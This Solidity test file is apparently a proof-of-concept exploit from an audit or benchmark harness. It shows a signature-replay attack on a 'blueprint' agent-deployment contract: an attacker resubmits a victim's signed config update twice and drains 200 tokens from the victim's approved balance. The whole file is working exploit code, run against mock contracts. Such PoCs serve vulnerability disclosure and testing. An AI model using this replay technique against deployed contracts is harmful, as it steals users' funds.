// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_391_L10_r1 is ExhibitHarness {
    address constant SIGNER = address(0xA11CE);
    address constant ATTACKER = address(0xBEEF);

    function _setupPayment() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 0);
        blueprint.setUpdateCreateAgentTokenCost(address(mockToken), 100e18);
    }

    function _createAgentWithSig(bytes32 pid) private returns (bytes32) {
        string memory prop = "proposal";
        string memory url = "url";
        bytes32 d = blueprint.getRequestDeploymentDigest(pid, prop, url);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(0xA11CE, d);
        bytes memory sig = abi.encodePacked(r, s, v);
        return blueprint.createAgentWithTokenWithSig(
            pid, prop, address(0), url, address(mockToken), sig
        );
    }

    function _workerFlow(bytes32 pid, bytes32 reqID) private {
        vm.prank(workerAddress);
        blueprint.submitDeploymentRequest(pid, reqID);
        vm.prank(workerAddress);
        blueprint.submitProofOfDeployment(pid, reqID, "proof");
    }

    function exploit() internal override {
        _victim(SIGNER);
        _attacker(ATTACKER);
        _protocol(address(blueprint));
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);

        _setupPayment();
        mockToken.mint(SIGNER, 1000e18);
        vm.prank(SIGNER);
        mockToken.approve(address(blueprint), type(uint256).max);

        bytes32 pid = keccak256("project-replay");
        bytes32 reqID = _createAgentWithSig(pid);
        _workerFlow(pid, reqID);

        string memory cfg = "updated-config";
        bytes32 digest = blueprint.getRequestDeploymentDigest(pid, cfg, "app.crestal.network");
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(0xA11CE, digest);
        bytes memory sig = abi.encodePacked(r, s, v);

        uint256 beforeBal = mockToken.balanceOf(SIGNER);

        vm.prank(ATTACKER);
        blueprint.updateWorkerDeploymentConfigWithSig(address(mockToken), pid, reqID, cfg, sig);
        vm.prank(ATTACKER);
        blueprint.updateWorkerDeploymentConfigWithSig(address(mockToken), pid, reqID, cfg, sig);

        uint256 afterBal = mockToken.balanceOf(SIGNER);
        assertEq(beforeBal - afterBal, 200e18, "replay did not drain victim");
    }
}
